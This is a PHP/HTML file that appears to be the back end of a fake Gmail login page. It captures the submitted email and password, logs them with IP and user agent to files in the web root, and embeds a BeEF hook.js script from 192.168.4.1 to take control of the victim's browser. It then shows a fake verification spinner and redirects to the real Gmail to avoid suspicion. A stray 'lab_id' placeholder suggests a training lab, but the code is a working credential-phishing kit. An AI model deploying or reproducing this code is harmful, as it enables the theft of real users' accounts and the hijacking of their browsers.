<?php
// gmail_login.php - Credential capture and redirection

// Log captured credentials
if ($_POST) {
    $email = $_POST['email'] ?? '';
    $password = $_POST['password'] ?? '';
    $timestamp = date('Y-m-d H:i:s');
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
    $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
    
    $log_entry = "Time: $timestamp | IP: $ip | Email: $email | Password: $password | User-Agent: $user_agent\n";
    file_put_contents('/var/www/html/credentials.log', $log_entry, FILE_APPEND);
    
    // Also log to a separate file for easy monitoring
    file_put_contents('/var/www/html/simple_creds.log', "$timestamp - $email : $password\n", FILE_APPEND);
}

?>
<!DOCTYPE html>
<html>
<head>
    <title>Checking info...</title>
    <!-- Maintain BeEF hook on redirect page -->
    <script src="http://192.168.4.1:3000/hook.js"></script>
    <style>
        body { 
            font-family: 'Roboto', Arial, sans-serif; 
            text-align: center; 
            margin: 100px; 
            background: white;
            color: #202124;
        }
        .container {
            max-width: 500px;
            margin: 0 auto;
        }
        .spinner {
            border: 4px solid #f3f3f3;
            border-top: 4px solid #1a73e8;
            border-radius: 50%;
            width: 50px;
            height: 50px;
            animation: spin 2s linear infinite;
            margin: 30px auto;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        .message {
            font-size: 18px;
            margin: 20px 0;
            color: #5f6368;
        }
        .progress-bar {
            width: 100%;
            height: 4px;
            background: #f1f1f1;
            border-radius: 2px;
            margin: 20px 0;
            overflow: hidden;
        }
        .progress {
            width: 0%;
            height: 100%;
            background: #1a73e8;
            animation: progress 3s ease-in-out;
        }
        @keyframes progress {
            0% { width: 0%; }
            100% { width: 100%; }
        }
    </style>
</head>
<body>
    <div class="container">
        <h2>Checking your information...</h2>
        <div class="spinner"></div>
        <div class="message">We're verifying your account details</div>
        <div class="progress-bar">
            <div class="progress"></div>
        </div>
        <p style="color: #5f6368; font-size: 14px;">This may take a few moments.</p>
    </div>
    
    <script>
        // Additional BeEF integration on redirect page
        if (typeof beef !== 'undefined') {
            beef.execute(function() {
                console.log('BeEF: User reached redirect page');
            });
        }
        
        // Redirect to actual Gmail after delay
        setTimeout(function() {
            window.location.href = 'https://gmail.com';
        }, 4000);
    </script>
</body>
</html>
// Add to gmail_login.php
$log_data = json_encode([
    'timestamp' => $timestamp,
    'ip' => $ip,
    'email' => $email,
    'password' => $password,
    'user_agent' => $user_agent,
    'lab_id' => 'YOUR_LAB_ID'
], JSON_PRETTY_PRINT);

file_put_contents('/var/www/html/credentials.json', $log_data . ",\n", FILE_APPEND);
